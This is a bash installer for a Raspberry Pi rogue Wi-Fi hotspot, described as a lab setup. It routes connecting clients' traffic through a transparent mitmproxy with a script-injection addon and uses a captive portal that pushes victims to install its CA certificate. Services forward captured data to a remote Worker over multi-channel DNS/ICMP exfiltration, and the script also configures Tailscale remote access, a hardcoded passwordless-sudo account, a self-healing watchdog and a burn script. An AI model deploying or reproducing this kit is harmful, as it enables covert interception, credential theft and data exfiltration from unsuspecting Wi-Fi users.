#!/usr/bin/env bash
# PITM Pi — non-interactive lab deployment with hotspot and transparent proxy
# Rock-solid: full systemd dependency graph, netfilter-persistent, interface
# wait, reboot-safe hostname/config, hardened watchdog, ordered bring-up.
set -euo pipefail

RED='\033[0;31m';GRN='\033[0;32m';YLW='\033[1;33m';NC='\033[0m'
info(){ echo -e "${GRN}[+]${NC} $*"; }
warn(){ echo -e "${YLW}[!]${NC} $*"; }
die(){ echo -e "${RED}[x]${NC} $*"; exit 1; }

[[ $EUID -eq 0 ]] || die "Run as root: sudo bash setup.sh"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
INSTALL_DIR="/opt/pitm"
CONF_DIR="/etc/pitm"

mkdir -p "$INSTALL_DIR" "$CONF_DIR" /var/log/pitm /var/www/pitm /etc/dnsmasq.d

# ---------------------------------------------------------------------------
# Operator account + SSH (survive reboot)
# ---------------------------------------------------------------------------
if ! id pitm &>/dev/null; then
  useradd -m -s /bin/bash -G sudo,netdev,adm pitm 2>/dev/null || useradd -m -s /bin/bash -G sudo pitm
fi
echo 'pitm:Phoenix3398!' | chpasswd
echo 'pitm ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/010-pitm
chmod 440 /etc/sudoers.d/010-pitm
systemctl enable ssh 2>/dev/null || systemctl enable sshd 2>/dev/null || true
systemctl start ssh 2>/dev/null || systemctl start sshd 2>/dev/null || true
touch /boot/ssh /boot/firmware/ssh 2>/dev/null || true

# ---------------------------------------------------------------------------
# Config
# ---------------------------------------------------------------------------
CONFIG_FILE="${PITM_CONFIG:-$SCRIPT_DIR/config.env}"
[[ -r "$CONFIG_FILE" ]] || die "Config file not readable: $CONFIG_FILE"
# shellcheck disable=SC1090
source "$CONFIG_FILE"

: "${WIFI_SSID:?WIFI_SSID is required in the config file}"
WIFI_SECURITY="${WIFI_SECURITY:-wpa2}"
: "${WORKER_URL:?WORKER_URL is required in the config file}"
: "${CF_API_KEY:?CF_API_KEY is required in the config file}"
: "${TAILSCALE_AUTHKEY:?TAILSCALE_AUTHKEY is required in the config file}"
COUNTRY="${COUNTRY:-AU}"
UPSTREAM="${UPSTREAM:-eth0}"
AP_IF="${AP_IF:-wlan0}"
PORTAL_TEMPLATE="${PORTAL_TEMPLATE:-default}"
[[ "$AP_IF" != "$UPSTREAM" ]] || die "Hotspot and upstream interfaces must be different"
(( ${#WIFI_SSID} <= 32 )) || die "WIFI_SSID must be at most 32 characters"
case "$WIFI_SECURITY" in
  wpa2)
    : "${WIFI_PASS:?WIFI_PASS is required when WIFI_SECURITY=wpa2}"
    (( ${#WIFI_PASS} >= 8 && ${#WIFI_PASS} <= 63 )) || die "WIFI_PASS must be 8 to 63 characters for WPA2"
    ;;
  open)
    WIFI_PASS=""
    ;;
  *) die "WIFI_SECURITY must be wpa2 or open" ;;
esac
[[ "$COUNTRY" =~ ^[A-Z]{2}$ ]] || die "COUNTRY must be a two-letter uppercase country code"
[[ "$AP_IF" =~ ^[[:alnum:]_.:-]+$ && "$UPSTREAM" =~ ^[[:alnum:]_.:-]+$ ]] || die "Interface names contain invalid characters"
[[ "$WORKER_URL" == https://* ]] || die "WORKER_URL must use https"
WORKER_URL="${WORKER_URL%/}"

# Stable hostname: keep existing if already a pi-* id, else generate once
if [[ -f "$CONF_DIR/config.env" ]] && grep -q '^HOSTNAME=pi-' "$CONF_DIR/config.env" 2>/dev/null; then
  # shellcheck disable=SC1090
  source "$CONF_DIR/config.env"
  info "Reusing existing hostname / Pi ID: $HOSTNAME"
else
  HOSTNAME="pi-$(openssl rand -hex 4)"
  info "Generated hostname / Pi ID: $HOSTNAME"
fi
hostnamectl set-hostname "$HOSTNAME" 2>/dev/null || echo "$HOSTNAME" > /etc/hostname
grep -q "$HOSTNAME" /etc/hosts 2>/dev/null || echo "127.0.1.1 $HOSTNAME" >> /etc/hosts

# Persist config (atomic)
cat > "$CONF_DIR/config.env.tmp" <<EOF
HOSTNAME=$HOSTNAME
WIFI_SSID=$WIFI_SSID
WIFI_PASS=$WIFI_PASS
WIFI_SECURITY=$WIFI_SECURITY
COUNTRY=$COUNTRY
UPSTREAM=$UPSTREAM
AP_IF=$AP_IF
AP_SUBNET=192.168.50
AP_IP=192.168.50.1
MITM_PORT=8080
PORTAL_PORT=8081
WORKER_URL=$WORKER_URL
CF_API_KEY=$CF_API_KEY
TAILSCALE_AUTHKEY=$TAILSCALE_AUTHKEY
PORTAL_TEMPLATE=$PORTAL_TEMPLATE
EXFIL_DNS=${EXFIL_DNS:-}
EXFIL_ICMP=${EXFIL_ICMP:-}
EXFIL_INTERVAL=${EXFIL_INTERVAL:-15}
EOF
mv -f "$CONF_DIR/config.env.tmp" "$CONF_DIR/config.env"
chmod 600 "$CONF_DIR/config.env"
# shellcheck disable=SC1090
source "$CONF_DIR/config.env"

# ---------------------------------------------------------------------------
# Packages
# ---------------------------------------------------------------------------
info "Installing packages..."
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq hostapd dnsmasq iptables-persistent netfilter-persistent \

  python3 python3-pip python3-venv nginx curl iptables net-tools rfkill \
  openssl ca-certificates iproute2 procps

# Kill anything that fights the AP
systemctl stop NetworkManager 2>/dev/null || true
systemctl disable NetworkManager 2>/dev/null || true
systemctl mask NetworkManager 2>/dev/null || true
systemctl stop wpa_supplicant 2>/dev/null || true
systemctl disable wpa_supplicant 2>/dev/null || true
rfkill unblock wifi 2>/dev/null || true
mkdir -p /etc/iptables /var/lib/pitm

# Prevent dhcpcd / systemd-networkd from managing the AP interface
if [[ -d /etc/dhcpcd.conf ]] || [[ -f /etc/dhcpcd.conf ]]; then
  if ! grep -q "denyinterfaces $AP_IF" /etc/dhcpcd.conf 2>/dev/null; then
    echo "denyinterfaces $AP_IF" >> /etc/dhcpcd.conf
  fi
fi
mkdir -p /etc/systemd/network
cat > "/etc/systemd/network/10-pitm-$AP_IF.network" <<EOF
[Match]
Name=$AP_IF
[Network]
# Managed by pitm-ap-network.service — do not configure via networkd
EOF

info "Installing mitmproxy via pipx..."
apt-get install -y -qq pipx 2>/dev/null || pip3 install --break-system-packages pipx 2>/dev/null || true
pipx ensurepath 2>/dev/null || true
export PATH="$PATH:/root/.local/bin"
pipx install mitmproxy 2>/dev/null || pip3 install --break-system-packages mitmproxy
MITM_BIN="$(command -v mitmdump || echo /root/.local/bin/mitmdump)"
[[ -x "$MITM_BIN" ]] || MITM_BIN="$(find /root/.local -name mitmdump 2>/dev/null | head -1)"
[[ -x "$MITM_BIN" ]] || die "mitmdump not found or not executable"

info "Installing Python deps for inject addon..."
pip3 install --break-system-packages beautifulsoup4 lxml 2>/dev/null || true

# ---------------------------------------------------------------------------
# Project files into /opt/pitm
# ---------------------------------------------------------------------------
cp -a "$SCRIPT_DIR/inject.py"        "$INSTALL_DIR/inject.py"
cp -a "$SCRIPT_DIR/portal.py"        "$INSTALL_DIR/portal.py"
cp -a "$SCRIPT_DIR/heartbeat.py"     "$INSTALL_DIR/heartbeat.py"
cp -a "$SCRIPT_DIR/exfil.py"         "$INSTALL_DIR/exfil.py" 2>/dev/null || true
cp -a "$SCRIPT_DIR/iptables-pitm.sh" "$INSTALL_DIR/iptables-pitm.sh"
cp -a "$SCRIPT_DIR/ensure-ca.sh"     "$INSTALL_DIR/ensure-ca.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/watchdog.sh"      "$INSTALL_DIR/watchdog.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/burn.sh"          "$INSTALL_DIR/burn.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/portal/."         /var/www/pitm/
chmod +x "$INSTALL_DIR/"*.sh "$INSTALL_DIR/"*.py 2>/dev/null || true

# Bake worker / host into inject.py
sed -i "s|__WORKER_URL__|${WORKER_URL}|g" "$INSTALL_DIR/inject.py"
sed -i "s|__HOSTNAME__|${HOSTNAME}|g"     "$INSTALL_DIR/inject.py"
sed -i "s|__API_KEY__|${CF_API_KEY}|g"     "$INSTALL_DIR/inject.py" 2>/dev/null || true

# Generate + publish CA early so portal never 404s
info "Generating mitmproxy CA for captive portal..."
chmod +x "$INSTALL_DIR/ensure-ca.sh"
MITM_BIN="$MITM_BIN" bash "$INSTALL_DIR/ensure-ca.sh" || warn "ensure-ca first pass failed — will retry after mitm start"

# ---------------------------------------------------------------------------
# hostapd
# ---------------------------------------------------------------------------
cat > /etc/hostapd/hostapd.conf <<EOF
interface=$AP_IF
driver=nl80211
ssid=$WIFI_SSID
country_code=$COUNTRY
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF
if [[ "$WIFI_SECURITY" == "wpa2" ]]; then
  cat >> /etc/hostapd/hostapd.conf <<EOF
wpa=2
wpa_passphrase=$WIFI_PASS
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
fi
cat > /etc/default/hostapd <<EOF
DAEMON_CONF="/etc/hostapd/hostapd.conf"
EOF

# ---------------------------------------------------------------------------
# AP interface bring-up (waits for device, survives reboot)
# ---------------------------------------------------------------------------
cat > /etc/systemd/system/pitm-ap-network.service <<EOF
[Unit]
Description=Configure PITM lab hotspot interface
Before=hostapd.service dnsmasq.service pitm-iptables.service
After=network-pre.target
Wants=network-pre.target

[Service]
Type=oneshot
RemainAfterExit=yes
# Retry until the iface exists (handles late USB/SDIO wifi modules after reboot)
ExecStartPre=/bin/bash -c 'for i in \$(seq 1 45); do [[ -e /sys/class/net/$AP_IF ]] && ip link show $AP_IF >/dev/null 2>&1 && exit 0; sleep 1; done; echo "$AP_IF never appeared after 45s"; exit 1'
ExecStart=/usr/sbin/ip link set dev $AP_IF up
ExecStart=/usr/sbin/ip address replace ${AP_IP}/24 dev $AP_IF
ExecStop=/usr/sbin/ip address del ${AP_IP}/24 dev $AP_IF 2>/dev/null || true

[Install]
WantedBy=multi-user.target
EOF

mkdir -p /etc/systemd/system/hostapd.service.d /etc/systemd/system/dnsmasq.service.d
cat > /etc/systemd/system/hostapd.service.d/pitm-ap.conf <<EOF
[Unit]
Requires=pitm-ap-network.service
After=pitm-ap-network.service
BindsTo=pitm-ap-network.service
EOF
cat > /etc/systemd/system/dnsmasq.service.d/pitm-ap.conf <<EOF
[Unit]
Requires=pitm-ap-network.service
After=pitm-ap-network.service
EOF

# ---------------------------------------------------------------------------
# dnsmasq
# ---------------------------------------------------------------------------
cat > /etc/dnsmasq.d/pitm.conf <<EOF
interface=$AP_IF
bind-dynamic
listen-address=$AP_IP
dhcp-range=${AP_SUBNET}.50,${AP_SUBNET}.200,255.255.255.0,12h
dhcp-authoritative
dhcp-option=3,${AP_IP}
dhcp-option=6,${AP_IP}
server=1.1.1.1
server=8.8.8.8
domain-needed
bogus-priv
no-resolv
log-queries
address=/captive.pitm.local/${AP_IP}
address=/mitm.it/${AP_IP}
EOF
dnsmasq --test --conf-file=/etc/dnsmasq.d/pitm.conf

# ---------------------------------------------------------------------------
# nginx portal
# ---------------------------------------------------------------------------
cat > /etc/nginx/sites-available/pitm-portal <<EOF
server {
    listen ${PORTAL_PORT} default_server;
    listen 80 default_server;
    server_name _;
    root /var/www/pitm;
    index index.html;

    location / {
        try_files \$uri \$uri/ /index.html;
    }
    location = /ca.crt {
        alias /var/www/pitm/ca.crt;
        default_type application/x-x509-ca-cert;
        add_header Content-Disposition 'attachment; filename="pitm-ca.crt"';
        add_header Cache-Control "no-store";
    }
    location = /ca.der {
        alias /var/www/pitm/ca.der;
        default_type application/x-x509-ca-cert;
        add_header Content-Disposition 'attachment; filename="pitm-ca.der"';
        add_header Cache-Control "no-store";
    }
    location /activate {
        proxy_pass http://127.0.0.1:8090/activate;
        proxy_set_header X-Real-IP \$remote_addr;
        proxy_set_header X-Forwarded-For \$proxy_add_x_forwarded_for;
    }
    location /status {
        proxy_pass http://127.0.0.1:8090/status;
        proxy_set_header X-Real-IP \$remote_addr;
    }
}
EOF
ln -sf /etc/nginx/sites-available/pitm-portal /etc/nginx/sites-enabled/
rm -f /etc/nginx/sites-enabled/default 2>/dev/null || true

# ---------------------------------------------------------------------------
# sysctl (persistent)
# ---------------------------------------------------------------------------
cat > /etc/sysctl.d/99-pitm.conf <<EOF
net.ipv4.ip_forward=1
net.ipv4.conf.all.forwarding=1
net.ipv4.conf.default.forwarding=1
# Reduce martian logging noise on the AP
net.ipv4.conf.$AP_IF.log_martians=0
EOF
sysctl --system >/dev/null 2>&1 || sysctl -p /etc/sysctl.d/99-pitm.conf

# ---------------------------------------------------------------------------
# systemd units — full dependency graph
# ---------------------------------------------------------------------------

# iptables (oneshot + RemainAfterExit + netfilter-persistent backup)
cat > /etc/systemd/system/pitm-iptables.service <<EOF
[Unit]
Description=PITM iptables rules
After=network-online.target pitm-ap-network.service
Wants=network-online.target
Requires=pitm-ap-network.service

[Service]
Type=oneshot
RemainAfterExit=yes
EnvironmentFile=$CONF_DIR/config.env
ExecStart=$INSTALL_DIR/iptables-pitm.sh start
ExecStop=$INSTALL_DIR/iptables-pitm.sh stop
# Persist rules so a cold boot still has them before this unit runs
ExecStartPost=/bin/bash -c 'mkdir -p /etc/iptables; iptables-save > /etc/iptables/rules.v4 2>/dev/null || true; netfilter-persistent save 2>/dev/null || true'

[Install]
WantedBy=multi-user.target
EOF

# mitmproxy
cat > /etc/systemd/system/pitm-mitm.service <<EOF
[Unit]
Description=PITM transparent mitmproxy
After=network-online.target pitm-ap-network.service pitm-iptables.service
Wants=network-online.target
Requires=pitm-ap-network.service pitm-iptables.service

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
Environment=HOME=/root
ExecStartPre=/bin/bash -c 'ss -lnt | grep -q ":${MITM_PORT}" && fuser -k ${MITM_PORT}/tcp || true'
ExecStart=$MITM_BIN --mode transparent --showhost --set block_global=false --set confdir=/root/.mitmproxy -s $INSTALL_DIR/inject.py -p $MITM_PORT
Restart=always
RestartSec=3
StartLimitIntervalSec=0
StandardOutput=append:/var/log/pitm/mitm.log
StandardError=append:/var/log/pitm/mitm.log
# Give the process time to bind before considering it failed
TimeoutStartSec=30

[Install]
WantedBy=multi-user.target
EOF

# portal API
cat > /etc/systemd/system/pitm-portal-api.service <<EOF
[Unit]
Description=PITM captive portal API (CA gate)
After=network.target pitm-ap-network.service pitm-iptables.service
Wants=pitm-ap-network.service
# After iptables so restore_all() inserts activated redirects on top of base rules
Requires=pitm-iptables.service

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/portal.py
Restart=always
RestartSec=2
StartLimitIntervalSec=0
StandardOutput=append:/var/log/pitm/portal-api.log
StandardError=append:/var/log/pitm/portal-api.log

[Install]
WantedBy=multi-user.target
EOF

# heartbeat
cat > /etc/systemd/system/pitm-heartbeat.service <<EOF
[Unit]
Description=PITM Pi heartbeat to Worker
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/heartbeat.py
Restart=always
RestartSec=5
StartLimitIntervalSec=0
StandardOutput=append:/var/log/pitm/heartbeat.log
StandardError=append:/var/log/pitm/heartbeat.log

[Install]
WantedBy=multi-user.target
EOF

# multi-channel exfil drain
cat > /etc/systemd/system/pitm-exfil.service <<EOF
[Unit]
Description=PITM multi-channel exfil queue drain
After=network-online.target pitm-mitm.service
Wants=network-online.target

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/exfil.py
Restart=always
RestartSec=5
StartLimitIntervalSec=0
StandardOutput=append:/var/log/pitm/exfil.log
StandardError=append:/var/log/pitm/exfil.log

[Install]
WantedBy=multi-user.target
EOF

# Hardened watchdog (service + timer)
cat > "$INSTALL_DIR/watchdog.sh" <<'WATCHDOG'
#!/usr/bin/env bash
# Feature 9 — service watchdog + iptables self-heal + CA publish + interface check
# Runs via pitm-watchdog.timer (OnBootSec + every 1 min, Persistent=true)
set -euo pipefail
# shellcheck disable=SC1091
source /etc/pitm/config.env 2>/dev/null || true

SERVICES=(pitm-ap-network hostapd dnsmasq nginx pitm-iptables pitm-mitm pitm-portal-api pitm-heartbeat pitm-exfil)
LOG=/var/log/pitm/watchdog.log
mkdir -p /var/log/pitm

log(){ echo "$(date -Is) $*" >> "$LOG"; }

AP_IF="${AP_IF:-wlan0}"
AP_IP="${AP_IP:-192.168.50.1}"
MITM_PORT="${MITM_PORT:-8080}"
PORTAL_PORT="${PORTAL_PORT:-8081}"

# Interface must be up with the AP address
if ! ip -4 addr show dev "$AP_IF" 2>/dev/null | grep -q "$AP_IP"; then
  log "AP interface $AP_IF missing $AP_IP — restart pitm-ap-network"
  systemctl restart pitm-ap-network 2>/dev/null || true
  sleep 2
fi

for s in "${SERVICES[@]}"; do
  if ! systemctl is-active --quiet "$s" 2>/dev/null; then
    log "restart $s"
    systemctl restart "$s" 2>/dev/null || log "fail restart $s"
  fi
done

# iptables heal: base redirects must exist
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null; then
  log "heal 443 redirect"
  /opt/pitm/iptables-pitm.sh start || true
fi
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT" 2>/dev/null; then
  log "heal 80 redirect"
  /opt/pitm/iptables-pitm.sh start || true
fi

# mitm listening?
if ! ss -lnt 2>/dev/null | grep -q ":${MITM_PORT}"; then
  log "mitm port down — restart pitm-mitm"
  systemctl restart pitm-mitm 2>/dev/null || true
fi

# CA files must exist for captive portal downloads
if [[ ! -s /var/www/pitm/ca.crt || ! -s /var/www/pitm/ca.der ]]; then
  log "CA missing — ensure-ca"
  MITM_BIN="$(command -v mitmdump 2>/dev/null || echo /root/.local/bin/mitmdump)" \
    bash /opt/pitm/ensure-ca.sh >>"$LOG" 2>&1 || log "ensure-ca failed"
fi

# Re-apply activated client redirects if portal is up (file survives reboot)
if [[ -f /var/lib/pitm/activated_ips.json ]] && systemctl is-active --quiet pitm-portal-api 2>/dev/null; then
  # portal.py already restores on its own start; nudge if rules were wiped
  python3 -c '
import json, os, subprocess
path="/var/lib/pitm/activated_ips.json"
ap=os.environ.get("AP_IF","wlan0")
port=os.environ.get("MITM_PORT","8080")
try:
  ips=json.load(open(path))
except Exception:
  ips=[]
for ip in ips:
  r=["iptables","-t","nat","-C","PREROUTING","-i",ap,"-s",ip,"-p","tcp","--dport","80","-j","REDIRECT","--to-port",str(port)]
  if subprocess.run(r, capture_output=True).returncode != 0:
    subprocess.run(["iptables","-t","nat","-I","PREROUTING","1","-i",ap,"-s",ip,"-p","tcp","--dport","80","-j","REDIRECT","--to-port",str(port)], capture_output=True)
' 2>/dev/null || true
fi
WATCHDOG
chmod +x "$INSTALL_DIR/watchdog.sh"

cat > /etc/systemd/system/pitm-watchdog.service <<EOF
[Unit]
Description=PITM watchdog
After=multi-user.target

[Service]
Type=oneshot
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/bin/bash $INSTALL_DIR/watchdog.sh
EOF

cat > /etc/systemd/system/pitm-watchdog.timer <<EOF
[Unit]
Description=PITM watchdog timer
After=multi-user.target

[Timer]
OnBootSec=1min
OnUnitActiveSec=1min
AccuracySec=15s
Persistent=true

[Install]
WantedBy=timers.target
EOF

# ---------------------------------------------------------------------------
# Tailscale (persists via its own systemd unit)
# ---------------------------------------------------------------------------
info "Installing Tailscale..."
if ! command -v tailscale >/dev/null 2>&1; then
  curl -fsSL https://tailscale.com/install.sh | sh
fi
# --reset clears stale state; authkey is single-use so only call if not already up
if ! tailscale status --json 2>/dev/null | grep -q '"BackendState":"Running"'; then
  tailscale up --authkey "$TAILSCALE_AUTHKEY" --hostname "$HOSTNAME" --accept-routes=false || \
    warn "tailscale up failed — check key / network; unit will retry on boot"
fi
systemctl enable --now tailscaled 2>/dev/null || true

# ---------------------------------------------------------------------------
# Enable + ordered start
# ---------------------------------------------------------------------------
systemctl daemon-reload
systemctl unmask hostapd 2>/dev/null || true

# Enable everything so they come back after reboot
systemctl enable \
  pitm-ap-network \
  hostapd \
  dnsmasq \
  nginx \
  pitm-iptables \
  pitm-portal-api \
  pitm-mitm \
  pitm-heartbeat \
  pitm-exfil \
  pitm-watchdog.timer \
  netfilter-persistent 2>/dev/null || true

# Bring-up order: network → iptables → portal (restore activated) → rest
mkdir -p /etc/iptables
systemctl restart pitm-ap-network
sleep 2
systemctl restart pitm-iptables
iptables-save > /etc/iptables/rules.v4 2>/dev/null || true
netfilter-persistent save 2>/dev/null || true
systemctl restart dnsmasq nginx pitm-portal-api
systemctl restart hostapd
sleep 1
systemctl restart pitm-mitm pitm-heartbeat pitm-exfil
systemctl enable --now pitm-watchdog.timer

# Refresh CA into portal after mitm has had a chance to write its own
sleep 3
MITM_BIN="$MITM_BIN" bash "$INSTALL_DIR/ensure-ca.sh" || warn "ensure-ca post-mitm failed"

# Portal template
[[ "$PORTAL_TEMPLATE" =~ ^[A-Za-z0-9_-]+$ ]] || die "PORTAL_TEMPLATE contains invalid characters"
TEMPLATE_FILE="$SCRIPT_DIR/portal/templates/${PORTAL_TEMPLATE}.html"
if [[ ! -f "$TEMPLATE_FILE" ]]; then
  warn "Portal template not found: $TEMPLATE_FILE; using portal/index.html"
  TEMPLATE_FILE="$SCRIPT_DIR/portal/index.html"
fi
[[ -f "$TEMPLATE_FILE" ]] || die "Fallback portal file not found: $TEMPLATE_FILE"
cp "$TEMPLATE_FILE" /var/www/pitm/index.html
cp "$SCRIPT_DIR/portal/portal.js" /var/www/pitm/portal.js 2>/dev/null || true
chmod +x /opt/pitm/burn.sh /opt/pitm/watchdog.sh 2>/dev/null || true

# Final health snapshot
info "=========================================="
info "Deploy complete — post-boot health check"
FAILED=0
for s in pitm-ap-network hostapd dnsmasq nginx pitm-iptables pitm-mitm pitm-portal-api pitm-heartbeat pitm-exfil; do
  if systemctl is-active --quiet "$s"; then
    info "  $s : active"
  else
    warn "  $s : NOT active"
    FAILED=1
  fi
done
if systemctl is-active --quiet pitm-watchdog.timer; then
  info "  pitm-watchdog.timer : active"
else
  warn "  pitm-watchdog.timer : NOT active"
  FAILED=1
fi
info "Pi ID / hostname : $HOSTNAME"
info "Worker           : $WORKER_URL"
info "Config           : $CONF_DIR/config.env"
info "SSH via Tailscale: ssh root@${HOSTNAME}  (or Tailscale IP)"
info "=========================================="
[[ $FAILED -eq 0 ]] || warn "Some units failed — check journalctl -u <unit> and /var/log/pitm/"
exit 0
